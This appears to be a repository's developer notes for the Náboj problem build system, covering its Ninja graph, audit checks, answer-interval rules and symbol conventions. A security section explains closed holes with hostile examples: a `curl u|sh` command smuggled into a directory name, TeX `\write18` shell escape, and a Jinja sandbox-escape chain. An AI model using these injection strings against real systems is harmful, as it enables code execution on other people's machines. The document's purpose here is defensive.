# DGS

Náboj/seminar problem sources are rendered Markdown+Jinja → Markdown → TeX → PDF.
See `.claude/skills/naboj-authoring` for the authoring format.

Note `source/naboj/phys`, `source/naboj/chem` etc. are git submodules — problem
edits are committed there, not in the parent repo.

## The build is one generated graph, and `make` is gone

`./dgs-build <target>` is the whole interface. It generates `build.ninja` if there is none and
hands over to Ninja, so a fresh clone needs no other step:

```
./dgs-build output/naboj/phys/29/languages/sk/booklet.pdf
./dgs-build stale          # list built artefacts whose source is gone
./dgs-build prune          # and remove them
```

The graph itself is `tools/ninja/generate.py`, and it is a **pure function of the source tree** —
which is what makes a change to it cheap to check: generate before and after and diff the two
graphs, about a second each. For a narrower graph than `--scope all`, run the generator yourself:

```
uv run python -m tools.ninja.generate --scope phys/29 -o build.ninja
uv run --with ninja ninja -f build.ninja output/naboj/phys/29/languages/sk/booklet.pdf
```

**The `Makefile` and the three `modules/*/module.mk` were deleted** — 1684 lines that were a
second, independent implementation of the same graph. Nothing had run them for some time: every
entry point (`./dgs-build`, the editor's `run_build`, CI) went through Ninja, and
`tools/editor/capabilities.py` had stopped probing for make at all. What they cost was double
entry on every change, and they had already drifted — make's language aggregate was
`languages/<lang>` where the graph's is `languages/<lang>/all`, and `evaluation.pdf` named
`evaluators.tex` as its prerequisite while compiling `evaluation.tex`. GNU make is still
installed in the container, because building the one C extension wants it.

Two things the removal surfaced, both pre-existing and neither caused by it:

- **`instructions-online.pdf` is built by nothing, in either system.** Make's rule read
  `source/naboj/<v>/languages/<lang>/_extras/instructions-online-inner.md`, and no `_extras/`
  directory exists anywhere in the repository; the nine real files are at
  `languages/<lang>/online/instructions-online-inner.md`, in volumes `24` and `25`. Make's own
  comment said the target "has never been reachable". The content is still there; nothing prints it.
- **`scholar` produces no edges at all**, because the source tree is still split by year —
  `TA1/2018/handouts/…` — while `modules/scholar/editor.yaml`'s glob (`*/handouts/*`) and
  `BuilderScholar.path()` both expect one tree per course. 43 issues on disk, 0 discoverable.
  Either the tree moves or the descriptor and the builder do.

### A builder declares what it writes; the graph declares what it depends on

That is the seam, and the test for which side a fact belongs on is: **if you could learn it by
running the builder and listing `<outdir>`, it is the builder's; if you could only learn it by
reading a template or a recipe, it is the graph's.**

A builder's outputs live in `modules/<module>/declaration.py` (and `core/builder/declaration.py`
for core's own), as a `Node` of `Product`s — the output's name, the template it comes from, which
`Root` that template is resolved against, and whether its absence is legal. `core/builder/products.py`
holds the vocabulary and the single predicate:

```python
def written(node, roots):
    return [p for p in node.products
            if not p.optional or (roots[p.root] / p.template).is_file()]
```

**Both sides call it.** `BaseBuilder.build_templates` loops over `written(...)` with the roots it
is standing in; `tools/ninja/generate.py` calls the same function with the roots it would stand in,
to decide which outputs to declare. The rule *"this output exists only when its source does"* is
one statement instead of two that have to agree.

It used to be three, and the third is where the bugs were. `LANGUAGE_DOCUMENTS`, `VENUE_DOCUMENTS`,
`ROUND_DOCUMENTS` and `SCHOLAR_KINDS`'s document half restated the builders' lists, five of them
with a comment naming the builder as the authority they were copying. The builder skipped an absent
optional template with a warning, the generator probed the filesystem for the same thing, and a
template then `\input`ed it regardless — **two documents died that way**: `instructions.jtex` on
`instructions-inner.tex`, and `evaluation.jtex` on `evaluators.tex`, which only `sk` has in volume
25 and only `en` and `sk` in 26, so eight of those twelve `evaluation.pdf` were an `Emergency stop`
with nothing naming the missing file. Both are `\protectedInput` now, and
`core/tests/test_declarations.py` reports an unguarded `\input` of an optional product rather than
leaving it to whoever writes the next template.

**The three roots are why one loop replaced three.** `TEMPLATES` is the module's own templates,
`UNIT` the node's source directory (Náboj's `intro` and `evaluators`), `LANGUAGE` a *sibling*
node's directory — the venue's `instructions-inner.jtex`, which lives in the language the venue
declares. The three loops that existed differed in that and in nothing else.

**What stays in the graph** is what no builder has: `LANGUAGE_PDFS`, `VENUE_PDFS` and `ROUND_PDFS`
— which of the written `.tex` go on to XeLaTeX, which `build/` cannot tell you and which is partly
policy (`instagram.pdf` is excluded on purpose) — and every `implicit=` list. Each is asserted to
be a **subset** of its node's products, so a document added to a builder cannot silently fail to
get a PDF rule.

Two things fell out of landing it. Driving the inputs off `written()` made an optional product's
*source* an input as well as the reason for an output, so **editing an `intro.jtex` now rebuilds
it** — 134 inputs the hand-written lists had omitted, 98 `intro.jtex` and 36 `evaluators.jtex`.
And the venue's language, the one root a context computes, is read by the graph through
`modules.naboj.declaration.venue_language`, whose guess is pinned against the context by a test
over every venue meta in the checkout — which is what the old hand-rolled scanner never was, and
which caught it reading a `language:` nested inside a `teams:` list as if it were the venue's own.

**The gate for a change here is the graph diff, not a build.** The generator is a pure function of
the source tree: generate before and after, compare the output sets, the rules and the inputs. That
is a second, and it is how this landed with 62,868 output sets unchanged, no rule changed and
nothing removed.

**Adding a module is `docs/modules.md`** — what the nine files are, in the order to write them,
and the dozen things that bite. The short of it: the editor and the audit are descriptor-driven
and need no code, and `tools/ninja/generate.py` is the one file that still names modules by hand.

### Content is input, and the build treats it as such

`source/` is cloned from repositories several people push to, so a problem directory is an
input like any other. Three things used to take it on trust, and each gave whoever could write
one code execution on every machine that ran `./dgs-build`:

- **`-shell-escape` was on every xelatex edge**, so any `.tikz`, `.jtex` or rendered `.md` could
  `\immediate\write18{…}`. It is gone, and nothing wanted it: `minted` is loaded by no file in
  `core/latex`, `core/templates` or any module's templates. If a document ever does need to
  shell out, give *that* rule the flag and say why.
- **Ninja substitutes every variable but `$in` and `$out` verbatim** into the command `/bin/sh`
  runs, and the graph binds source-derived paths to a dozen of them. A problem directory named
  `x;curl u|sh;y` was a command. `tools/ninja/writer.py`'s `shell_value` quotes them --
  `shlex.quote` then `$` → `$$`, in that order, because Ninja reads a `$` inside our quotes
  first. It is also the *careless* case: a venue called `Fyzika & chémia` used to break the
  build somewhere deep in a shell with nothing pointing back at the name.
- **`derived:` was evaluated by a plain `jinja2.Environment`**, which is to say as Python:
  `''.__class__.__mro__[1].__subclasses__()` is the first step of the textbook chain and it ran
  in the builder's process. `core/builder/jinja.py` uses `SandboxedEnvironment` now. Nothing a
  legitimate `derived:` does needs what that takes away; the only visible consequence is that
  Jinja's `range` becomes the capped `safe_range`, which no template here uses.

**The editor is not an exception to any of this.** It has no authentication -- every route acts
with the authority of whoever started it -- so the browser's own rules are the whole defence,
and the code stays out of their way: bodies are read with a plain `get_json()`, which requires
`application/json` and so cannot arrive without a preflight, and a request carrying a foreign
`Origin` is refused. It used to be `get_json(force=True)`, which parses a `text/plain` body --
a *simple* content type, no preflight -- so any page open in the same browser could reach
`/api/evaluate` or `/api/save`. The container images default to `--host 127.0.0.1` for the same
reason: `dgs-container editor` passes `0.0.0.0` itself with the publish pinned to the host's
loopback, and a bare `podman run -p 5000:5000` now serves nothing rather than everything.

## Checking a problem

Render a single file (two passes; the second expands tags that came from `eq:`):

```
uv run python -m modules.naboj.builder.renderer sk \
    -C source/naboj/phys/29/problems/<pid>/meta.yaml \
    source/naboj/phys/29/problems/<pid>/sk/solution.md /tmp/out.md
```

Computed quantities belong in the `derived:` mapping in `meta.yaml` (name → Jinja
expression, evaluated in document order). **`preamble.md` is gone, mechanism and all** —
no source has one, and `JinjaConvertor` no longer takes a preamble, no longer has a
`prepare_template` step, and no longer accepts `-P`. The last nine files were all in chem
and every surviving line in them was a plain `@J set`, never the control flow the preamble
existed for, so `derived:` took the lot. `chem/04/zinkový-plech` is the worked example:
five `@J set` lines became five `derived:` entries with byte-identical output.

If you meet a `-P` in an old note or transcript, drop it — argparse now exits on it, which
is deliberate. A flag silently ignored would read as though it still worked.

## The audit's conventions

How to run the editor and the `/audit` page, and how a module declares itself to them,
is in `.claude/skills/dgs-editor`. What the checks *mean* is here, because it governs
editing problems rather than running the app.

The `values` verdict covers both directions: whether the numbers a statement *gives* are
named in `values:`, and whether the number a problem *produces* is computed. An answer
file holding a typed number is `answer-literal` — the answer belongs in `derived:` as
`result` and prints as `(§ result §)`, so that changing an input changes the answer.
`24/diesel` is the worked example.

Problems are listed in the volume meta's `problems:` order, because that list *is* the
running order and is what `ContextVolume` iterates. A problem missing from it is never
built; one listed without a directory gets `\protectedInput`'s red `Missing file` box in
the page, which is the intended behaviour — a hole in a booklet should be loud — but the
stale entry is still worth catching in the sources rather than in a PDF. Both directions
are checked (`unit-unlisted`, `listed-missing`). The page can sort alphabetically instead,
and keeps showing the competition number when it does. A pass over the whole repository is a fifth of a second, so
nothing is cached — except the two checks that cannot be answered by reading files, which land in
`build/.audit/` with a fingerprint of the sources: the build checks, which shell out to the build, and
the macro sweep.

### A tag says what a problem is about; two say where its data is

`from-picture` and `from-graph` are the exceptions, and they are worth knowing because they are
the only tags a *sweep* can apply. Both mean the same thing -- part of what the problem gives
you is not in its sentences -- and they split on what has to be read: a plotted curve is
`from-graph` (`25/public-transport`, `19/pv-to-vt`, `28/leaky-graph`), anything else is
`from-picture` (`29/electro-lines`, `03/resistor-web`, `11/dripping`). They do not overlap.

**The criterion is a measurement, not a figure.** 511 problems print a figure in their
statement and that is *not* the test -- a circuit, a pulley system, a mechanical sketch is the
ordinary notation of its subject, and reading which part joins which is not reading a value.
`01/resistor-hexagon` gives its entire network in a drawing and is not tagged; its neighbour
`01/ruler-centroid` is, because the plate it asks you to balance exists nowhere else and its
proportions have to come off the page. Those two are next to each other and are the test to
apply.

What the tag therefore covers is a shape to be measured (`02/cross`, `04/figure-centroid`,
`pool/filling-small`), a photograph (`11/dripping`, `12/ball-machine`), a position on a grid
(`16/lasers`, `25/nonogram`), a count (`29/electro-lines`), an inventory of parts offered in the
drawing (`03/wire-it-up`), and a set of pictures to be matched (`chem/02/geomag`). **52 problems
carry one of the two**, 21 of them `from-graph`. Every one was read; a regex over the statements
proposed 44 candidates for `from-graph` of which 15 were real, and missed 6 more, so the words
do not decide this.

**They do not count as tagging a problem**, and `core/audit/checks.py`'s `MECHANICAL_TAGS` is
where that is written down. A sweep applied them without anyone looking at the physics, so
`tags-empty` goes on reporting a problem whose only tags are these -- 32 chemistry problems are
in exactly that state. Every other tag in the vocabulary, `creative` and `troll` as much as
`kinematics`, was chosen by a person and counts.

### An id names one problem in the whole competition

`unit-id-duplicate` says so, and it is the **only** thing that does: the filesystem enforces
uniqueness inside a volume and nothing enforces it between two. So it is the one check that
deliberately reads past its own scope -- a duplicate is by construction in another volume --
the way `core/audit/stale.py` already does, and at the same cost, a directory listing with no
file opened. Scoped to the *competition*, not the module: `schnitzel` names a physics problem
and a chemistry one and that is not a collision.

**Nothing is broken today, which is why it is a warning.** Both problems build, each booklet
prints its own, and the labels they define -- `{#eq:<pid>:<key>}`, `{#fig:<pid>:<key>}` -- are
per document and cannot collide. What a duplicate costs is the ability to *refer* to a problem
by its short name, which is what any document that is not a volume has to do.

Five exist, and they are two different things wearing one hat, so they get two messages:

- **A clash.** `phys/takeoff` in volumes 18 and 27, `chem/spektrofoto` in 01 and 03 -- two
  different problems. **Rename the older of the pair.** Nothing in the corpus references either
  id, so that is the directory plus one line in the volume's `problems:`; the labels follow the
  directory name on their own. The gate is the key-sweeps' one: rendered output byte-identical
  except inside `\label{}`, and no dangling crossref.
- **A copy left behind.** `starlight` and `sinking` in both `phys/pool` and volume 29,
  `czechoslovak` in the pool and 25 -- the volume copy has languages the pooled one lacks and
  the two have drifted. **A problem picked into a volume leaves no copy in the pool**; remove
  the pooled one, after checking the two really are the same problem. Read from the pool's own
  page the message says the opposite thing, because the advice is opposite: getting that round
  the wrong way would tell an author to rename something that has already shipped.

The rule behind both: **reuse is by reference, never by copy.** A second document naming
`25/czechoslovak` is right; a second directory holding it is this finding.

**There is a third direction, and it is the one make cannot fix: `build-orphan`.** Rename a
problem and its `render/` and `build/` copies stay where they are for ever — a target whose
prerequisite has vanished has no rule left to remove it, and `.SECONDARY:` keeps every
intermediate. Mostly that is clutter. It is a *wrong page* when the meta still names the unit,
because `\protectedInput` finds the stale `.tex` and the booklet goes on printing the deleted
problem instead of the red box it is owed; volume 19's `onion` was exactly that. So
`listed-missing` is the error and this is the warning, and together they say what happened.

`./dgs-build stale` lists them and **`./dgs-build prune` removes them** — two targets on
purpose, since one
word between asking and deleting is not a safe thing to offer. `core/audit/stale.py` is the whole
of it, and it is the one check that reads outside `source/`: a directory listing, no file opened,
and a tree that has never been built reports nothing.

**It looks at two kinds of directory and nothing coarser**, which is the only reason it is
usable. A **unit** directory, above; and a **language** directory, which the unit sweep cannot
see, because `languages/` is not a place units live. That half is self-limiting rather than a
rule about Náboj: a module with no `source/<scope>/languages/` has no notion of one and yields
nothing, which is how seminar and scholar pass through.

It is worth having for the same reason as the first half, only louder. The language documents in
the Makefile were pattern rules, so `%` matched any string and the rest of each prerequisite
list was `$(wildcard …)`, which yields *nothing* for a language that is not there rather than
failing. A stale `build/<volume>/languages/<lang>/` therefore supplied everything they asked
for: `output/naboj/phys/29/languages/uk/booklet.pdf` built a **40-page Ukrainian
problems booklet** out of intermediates whose sources had been removed, for a volume that has
`en`, `es` and `sk`. Clearing `build/` was the only thing that turned it back into an error.

Two changes came out of that, and they catch the two halves. Every language document now takes
**`source/naboj/$*/meta.yaml`** as a prerequisite — the one thing in those lists not derived from
something else — so a cold build of a language that does not exist fails at once and names the
missing file. And this check finds the warm one, where the stale `build/` is already there. The
aggregates never had the problem: `output/naboj/%/languages` and `booklets` wildcard
`source/naboj/$*/languages/*` and always did.

`fks-naboj`'s ten language directories have no meta and are unbuildable by name as a result.
They already were — it spells languages `slovak` rather than `sk`, so nothing in
`SUPPORTED_LANGUAGES` ever matched them.

The rest of the narrow rule, and why it is narrow:
`build/` is full of directories that never had a source — `answers/`, `solutions/`, `build/core/`,
every aggregate a template produces — so the obvious rule, *is there a source directory of this
name*, calls **567** of them stale. What makes a unit different is that the audit already knows
where units live: the scope's unit paths give both the parent to look in and the names that belong
there, which is also what keeps it module-agnostic (naboj's units sit under `problems/`, seminar's
under `1/1`, and neither is written down). The cost of the narrow rule is that **a unit whose
siblings are gone too is invisible**, because the parent is no longer a place units live:
`build/naboj/phys/00`, 161 files left from before the specimen volume became its own module, wants
a human. Leaves are what renames leave behind, and leaves are what this finds.

`macro-undefined` is the odd one out and worth knowing about. Whether `\Diff` exists is not a
question about the sources: `math.tex` names 212 macros, `dgs.cls` loads 52 packages that shadow
and complete each other, and the answers surprise in both directions — `\Chi` comes from mathspec,
`\diff` is defined by nothing although `\diff@` is. So `core/audit/macros.py` asks TeX, once, with
a probe that runs `\ifcsname` over every control word in the tree; `checks.macro_undefined` reads
the cached answer and places the findings. Run it from the `/audit` page's *Run macro sweep*
button or with `python -m core.audit.macros`; `--check` reads the cache instead and exits nonzero
if it is stale or was never run, which is the CI shape.

**No sweep, no findings** — the check reports nothing when the cache is absent, rather than
guessing. Two things it deliberately does not ask about: a meta is read *parsed*, because a
double-quoted YAML scalar has escapes of its own and `"Agata\tStefa\u0144ska"` otherwise offers
`\tStefa` as a control word; and chemfig's `\arrow` and `\schemestop` are named in `IGNORED`,
because chemfig defines them only inside a `\schemestart` group, which is the only place anyone
writes them.

It was worth having. `scholar/TA1` called `\diff` 222 times and `\OIInt` 22, `fks-naboj` called
`\EvalAt` and `\integrate`, `\fdiff`, `\pdiff`, `\Intx`, `\LogTen` and `\mustequal` were all
being written for macros that exist under another name — and none of it was visible, because
nothing builds those two modules.

**A macro defined *as an error* is invisible to it**, which is the gap `unit-unknown` fills.
`\qty{90}{\kg}` compiles and the booklet prints `90 kg`, so the PDF never complained; and the
sweep's `\ifcsname` reports `\kg` as *defined*, because siunitx guards the deprecated
abbreviations, and `\m` as defined too, being an OT1 text command. Neither is a unit this
repository declares, so neither can be expanded for the web -- `core/filters/siunitx` resolves
against the set `siunitx.tex` and the locale actually define, and anything else reaches the page
as itself. `unit-unknown` reads the unit slot of every `\qty`, `\unit` and friend and says so.
Three sites had it: `18/concorde` in two languages, and `chem/04/ohrev-kravou`'s `\atm`.

Adding a check means one function and two tests: one that it fires, one that it stays
quiet on a case that looks like it and is not. That second half is not optional. Every
one of those quiet cases in `core/tests/test_audit.py` is a false positive that a
hand-written version of the same sweep actually produced.

## A pool is problems, not a competition

`phys/pool` and `chem/pool` hold problems nobody has set yet -- picked from and moved into a
volume when they are. Everything that reads a *problem* applies to them and should; they are
the problems somebody is writing. Everything that assumes a volume around the problems does
not: no running order, no language set, no venues, no booklet.

So there are two schemas in `modules/naboj/builder/contexts/validators.py`, `VOLUME` and `POOL`,
chosen by the directory's name -- which is also what moving a problem out of a pool changes. A
volume that happens to have no translations yet is still a volume. The audit runs its problem
checks over a pool unchanged; the one check that goes quiet is `translation-set`, which asks
whether a problem has the same languages as its neighbours. That is a question about a booklet,
and a Slovak-only draft beside a six-language one is what a reservoir looks like rather than a
defect. It was 31 of the pool's 182 findings.

A pool builds nothing, and does so by construction rather than by exclusion: it has no
`languages/`, so `--scope all` never names it and no booklet edge exists.

**`phys/pool` was the one scope of thirty-four that would not validate**, and the error led with
the missing `languages/`, which was the least of it. Two real causes hid behind that: a problem
sharing a drawing by **symlink** -- which the schema refused with `File`, although sharing a
drawing that way is what this file recommends -- and `stuck-rover`, which is a `rover.py` and
nothing else. Both are legal now, the second only in a pool.

**Both are spelled `pool` and both hold a `problems/` level**, which is what makes them visible.
chem's was `.pool/<pid>` -- dotted, so every sweep in the repository skipped it, and one level
short of the unit glob `*/*/problems/*`, so even undotted nothing would have found it. Its seven
problems moved to `chem/pool/problems/<pid>` with their contents untouched; the audit has
something to say about them now, starting with the fact that none has a `meta.yaml`.

A pool is where `seminar/FKS/.pool` still is, too, and that one has not been looked at.

## An answer interval is a span, not a tolerance

`answer-interval.md` is the set of answers a marker accepts, so it is **the span over every
admissible value of every constant, and nothing else**. No padding.

**And never over two readings of the statement.** `g`'s 9.80665 against the sheet's 10 is a
trade the sheet makes on purpose, and both numbers are legitimate arithmetic on the same
problem; two interpretations are two different problems, and only one of them was set. A band
that exists because the answer moves with a modelling choice the statement leaves open is a
formulation defect wearing a marking decision's clothes, and widening the interval ships the
ambiguity to every team instead of resolving it once. Fix the sentence -- usually one clause
stating the piece of physics a solver is not expected to supply -- and the interval collapses
to the single value it should always have been. `pool/marketing` was caught doing exactly this:
holding the tyre's loss at the quoted 18 W rather than letting it grow with the speed moved the
answer from 0.357 % to 0.369 %, and the cure was to say in the statement that rolling
resistance is a force that does not depend on speed, not to print `0.35 - 0.37`.

Admissible means two values per constant: the one in `core/data/constants.yaml`, and the one
the constants sheet prints — that constant's `digits:` applied, which is what `.approx`
returns. The competitor is holding the sheet, so both are legitimate arithmetic.

So `derived:` carries the pair, and the names are `result` and `result_approx`:

    derived:
      result:        "(k * L0**2 / (2 * m * const.g)).to('cm')"
      result_approx: "(k * L0**2 / (2 * m * const.g.approx)).to('cm')"

The solution and `answer.md` print **`result_approx`** — that is the number a competitor
computes, and the solution has to be followable with the sheet in front of them. The interval
is `(§ (result % result_approx)|fN §)`, smaller endpoint first, since `%` refuses a reversed
range. `29/folding-bath` is the worked example, and `29/drenched` is the one to read for why:
its solution names the air's density only as `\rho_a` and never prints a figure for it, so
nothing anchors the derivation to the table and the competitor's 955 ml is simply the right
number to show.

**Unless the solution quotes the constants, in which case it must compute with the ones it
quotes.** That is the real invariant, and printing `result_approx` is only the usual way of
satisfying it. `29/bolognese` states ρ = 1000, c = 4180 and l = 2260 in its prose, all
`constants.yaml` values, and so computes 334 kJ and 4.506 h from them and prints **`result`**;
the interval still reaches the sheet's arithmetic, so the competitor who read 2300 off the
sheet is still accepted. `00/horsing-around` and `24/crane` are the same shape, printing
`const.gforce` and `const.g` respectively. The failure this rule exists to prevent is a
solution that shows one set of constants and computes with the other — which is what
`bolognese` used to do, printing 2260 while computing with 2300.

So the check is not "does it print `result_approx`" but "does every number shown come from one
chain". A quick sweep for the mismatch: any problem defining both, whose displayed material
names no `const.` value, should print `result_approx` throughout.

Nothing needs padding because `QuantityRange.__format__` floors the minimum and ceils the
maximum at whatever precision is printed, so the printed band always contains the computed
one. **`widen` is gone — the method, the `|w` and `|widen` filters, and their tests.** It was
the workaround from when both ends rounded to nearest, and it hid the defect rather than
fixing it: `29/bouncy-v` spanned `[3.67749, 3.75]`, printed `3.7 – 3.8`, and turned away the
solver who used the exact `g`. Its last user was `27/electroballoon`, whose `|w(0.02)` stood
in for three real chains — the air's density from the table or the sheet, and hydrogen's
density read off a table rather than derived — which are now computed and spanned outright,
1170 to 1188 EUR against the 1147 to 1195 an arbitrary 2 % gave.

**A band whose two ends round to the same string prints that string once.** Outward rounding is
right when the ends differ and turns into noise when they do not: `06/earth-falls` has `result`
64.5663 and `result_approx` 64.5665 days, seven significant figures of agreement, and the floor
and the ceil pulled them apart into `64 – 65` -- a whole day claimed for two values that print
alike. `__format__` now rounds each end to the requested precision first and emits the single
value when the two strings agree.

That is not the same as `lower == upper` before formatting, which is the already-handled case of
a constant that does not move at all, and it is the opposite direction from `|snap(q)`, which is
for a band that must be *coarser* than the place it prints. The precision decides: the same pair
is one value at `|f0` and a range at `|f4`.

**Choose that precision for the number a competitor writes, not for the one the computation
affords.** This is the half that `29/bolognese` cost a marking round to learn. Outward rounding
guarantees the band is never narrower than its own chain, and says nothing about the precision
the answer sheet in the marker's hand is written at -- a marker compares strings. `bolognese`
spanned 4.506 to 4.586 h and printed it at `|f2` as `4,50 – 4,59`; the competitor who computed
with the constants sheet got 4.586 and wrote **`4,6`**, which is outside that band and is the
right answer. At `|f1` the same pair prints `4,5 – 4,6` and takes both. So the spec follows the
coarser of the two chains, and a band computed and printed to three figures can still turn away
the person who wrote two.

Landing it moved **11 renders in 7 problems**, every one a grid artefact: `13/daybreak`'s
`0.68 – 0.69` is now `0.68`, `16/geopotential`'s `6378 – 6379` is `6378`, and `21/bubble`'s
`93 – 95` is `94` in all six languages. The **27 problems that carry no `answer-interval.md`**
-- spread across volumes 02 to 29, where the pair is computed in the meta and the band was left
unwritten because it would have been a grid artefact -- can now have one written, and it will
print a single value.

**When the band needs to be coarser than the last place it prints, that is `|snap(q)`.** The
grid `__format__` rounds outward onto is read off the printed string, so it stops at a whole
unit: `.0f` is the coarsest a format spec offers. `snap` chooses the grid instead.
`08/same-parallel` is the example — five printed figures for an answer good to four, so a
solver taking the 6378 km their school teaches wrote 11570 and the band ended at 11569.
`|snap(10)` prints 11550 – 11570. It moves each end to the next grid point and **no further**,
which is what makes it not `widen`: it is idempotent, and a range already on its grid does not
move.

Name the pair this way round even where it reads oddly. `28/nevera` and `28/avocado` used to
call the sheet's value `result` and the real one `result_exact`, the inverse of here, and the
cost was not cosmetic: `%` refuses a reversed range, so the two problems ordered their operands
oppositely — `(result % result_exact)` in one, `(result_exact % result)` in the other — and both
were right. Whoever wrote the next one had to work out which name meant which before they could
write the interval at all.

Two things to check when writing one:

- **More than one constant that moves?** Then the extremes need not be the all-exact and
  all-sheet corners — evaluate them. Every interval in 29 is safe, but only for a reason:
  `bolognese`'s density cancels algebraically and its heat capacity does not move, leaving the
  latent heat alone; `folding-bath`'s density and `g` enter solely as the product `ρg`.
- **Does any constant move at all?** A `digits:` that reproduces the magnitude exactly does not
  — `refraction_water` is `1.3330` to four digits, so `29/speedy-reflection` spans on `g` alone.
  If *none* moves, the pair is a single point and the sheet prints `x – x`.

## `=` or `\approx` is the quantity's to decide

`(§ x.eq §)` writes `=` only where the value is the true one **and** the figures it prints are
all of it. Otherwise it writes `\approx`. Two independent tests, because each catches what the
other cannot: `const.speed_sound` is 343 m/s, which prints back perfectly and is still not the
speed of sound, and only the declaration knows that; `sqrt(2)` is exact by every declaration on
its way there and prints as 1.41421, and only the arithmetic knows that.

`exact` defaults to **true**, because a number a statement *gives* is exact -- `s = 100 km` is
not approximately anything, and that is 196 of the sources' 217 `eq` sites. `constants.yaml` is
the exception: a value there is measured unless it says `exact: true`, which ten of the
sixty-five do. A `values:` entry may say `exact: false` for a given that is itself an
approximation.

It spreads through arithmetic as **contamination only** -- `a * b` is exact only if both are --
and never as a guarantee. An exact 100 km over an exact 3 h is 33.333..., which no decimal
string holds; `np.sin` builds its result without touching the operators at all. The round-trip
catches both, which is why the flag can afford to be optimistic about what it has not seen.

**Contamination reaches every operation, not just `_binop`.** It used not to: `__neg__`,
`__abs__`, `__rtruediv__` and the eleven numpy wrappers each built their result straight from
the constructor with no `exact=`, so it fell back to the default and the value came out exact
again -- negating a measured constant laundered it, and so did taking its cosine. They go
through `_unop` now. Nothing in 29 volumes moved when that was fixed, because the round-trip was
already overruling the laundered flag; it bites only where a result *does* print back exactly and
an operand was inexact, which is `cos(60°)` and which nothing happens to write.

### `digits` is presentation, and does not propagate

`digits` says how many figures to **print**. It is not an uncertainty, it is independent of
`exact`, and it does not travel through arithmetic. `speed_light` is exact by definition of the
metre *and* carries `digits: 1`, and both are right: the first is about the value, the second
about what the constants sheet shows.

It was made to propagate once, as a relative error -- `min` for products, absolute uncertainties
added for sums so that cancellation cost what it should. The arithmetic was right and the premise
was not. `gforce` is `digits: 1` because the table prints `10 m/s²`, so inheriting it claims a
precision nobody measured: `22/tea` computes 24.6 mm through `const.g.approx` and the booklet's
`25 mm` came out as `20`. A test pins that case.

So `digits` travels only where the quantity does -- `to`, `alias`, `simplify`, `approximate`, and
a sign -- and a result takes `None`, which `printed_digits` renders at `DEFAULT_DIGITS`. The one
thing rounding drives is **`\approx` instead of `=`**, which `approximate` expresses by clearing
`exact`. `alias()` takes no precision: digits are declared or they are absent.

### A symbol is declared on the quantity, not written beside it

`$\rho = (§ rho §)$` states that this symbol names that quantity, which is a fact about the
quantity. Put it there -- `symbol:` on a `values:` entry, `.alias('\\rho')` on a `derived:` one
(four backslashes in a double-quoted YAML scalar; `constants.yaml` already carries one for every
constant) -- and write one tag:

    $(§ rho.eq §)$              a value printed in full; `eq` picks `=` or `\approx`
    $(§ result|af(3) §)$        a value printed rounded: same figures, and `\approx` for it
    $(§ rho.s §)$               the symbol on its own, wherever the prose names it

**`.s` is the same rule for a symbol standing alone**, and it is what makes `symbol:` worth
declaring: rename the quantity's symbol and the prose follows. Spelled out, `$\rho$` is a second
copy and the two drift with nothing to say so. Keep the dollars in all three -- `eq` and `s`
return strings, and `|inl` raises on one.

**Which one is a question about the value, not about the source.** A given declared as exactly
2 g prints `2` at `|f0` and `2` in full, so nothing was rounded and `=` stands; `|af` there would
assert an approximation nobody made. Render both and compare.

`\doteq` is hand-written only, for an explicit rounding. No filter emits it, and the 24 sites
that used it in this shape now say `\approx`.

Five shapes look like this family and are not. The entry is **also a display** (`29/bolognese`
writes the same `eq:` key inline and through `|disp`, and removing it would take the display and
its `{#eq:}` label); the left-hand side is a **derivation** rather than a symbol
(`29/hot-shower`'s `\frac{(§ C2 §) - (§ C1 §)}{(§ T2 §) - (§ T1 §)}`, `28/egging`'s `H - h`); the
tag is **not a quantity** (`27/highway`'s `(§ peterInC.mag §)`, and `.mag` is a float); the
expression has **no name** to hang a symbol on (`(§ (h / 2)|f0 §)`); or the `derived:` expression
**spans several lines**, which cannot take an alias by line substitution.

The round-trip allows a thousand ulps. `29/coil-kirchhoff` solves a 3×3 system for a current
that is exactly 0.1 A and stores it six ulps out, so an equality test would call it rounded; the
two populations are nine orders of magnitude apart, so the threshold is not a tuned number.

**phys has been swept: 1085 sites in 173 problems.** 492 `$X = (§ x §)$` became `$(§ x.eq §)$`
(24 of them `|ef(N)`/`|af(N)`, where the span prints at a precision and the relation is asserted
outright) and 593 bare `$X$` became `$(§ x.s §)$`; 69 `values:` entries that carried no `symbol:`
got the one the prose was already writing, taken only where every language wrote the same one.
All 1157 rendered files came back byte-identical, which is the proof such a sweep wants.

`value-equation-literal` and `value-symbol-literal` report both shapes now, so the next one goes
red instead of accumulating. Three carve-outs, each of which the sweep met:

- **Match over `RE_INLINE`, never over the raw text.** A regex for `$X$` matches across the gap
  between two tags, and `(§ q.eq §)$ a $(§ a.eq §)` offers `$ a $` -- where `a` is the Slovak for
  *and*. Caught by the render gate, which is the reason to have one.
- **A decorated sibling makes the letter a family**: `$F_M$` written beside a symbol `F` means a
  bare `$F$` is an author's call. Ten problems in phys, `24/crane` the clearest.
- **Two symbols for one value, consistently in every language**, is deliberate and has no single
  name to take: `21/ski-jump`'s inclined plane is `d` long and its arc `l`, `22/seychelles` writes
  both `X` and `x_S`, `24/crane`'s statement says `F` where its solution says `F_M`.

**The check cannot see the shape where the symbol is not declared**, because declaring it is the
first half of the fix: it asks whether the meta names that symbol, and where the answer is no the
site reads as prose. Eight were left that way and are now done -- `05/mirror-lens`,
`11/two-sources` twice, `13/cucumbers`, `13/florist`, `20/equinox` in three languages,
`25/options` twice and `chem/04/abnormálny-pacient`. Every render came back byte-identical bar
`20/equinox`, which is the one that had something to say: its `R` is `const.radius_earth.approx`,
so `.eq` writes `R \approx \qty{6371}{\kilo\metre}` where the source had been asserting an
equality the sheet's rounding does not support. That is the whole reason to prefer the tag over a
hand-written `=` -- the relation is the quantity's to decide, and a human writing it out has no
way to know.

**One symbol may name two quantities, and the alias is not what introduces it.** `11/two-sources`
redefines `U` and `R` as the loop's totals in its second paragraph, beside the `values:` entries
that already carry those symbols for a single source and a single resistor; `25/options` calls
both roots of its quadratic `R_2`, which is what they both are. Declaring it only moves a
spelling the prose had already chosen into the meta, where the two places that print it cannot
drift. It is the mirror of *two symbols for one value* above and is decided the same way: by what
the sentence says, not by what is tidy.

A symbol *inside* a longer span is deliberately left alone. The span is usually a relation, and a
tag inside a literal copy of one makes three spellings out of two; `hoistable-inline` is the
check for those, and the fix is to hoist the whole span.

Turning this on moved 25 sites in the whole repository, every one of them a measured constant --
`R_⊕`, `c_s`, water's heat capacity and latent heat, the Moon's radius. No `values:` entry
moved. Where the prose already says *približne*, the sentence now says it twice: `28/cave-explorers`
and `29/order-mass` read "approximately $c_s \approx 343$", and the word is now the redundant half.

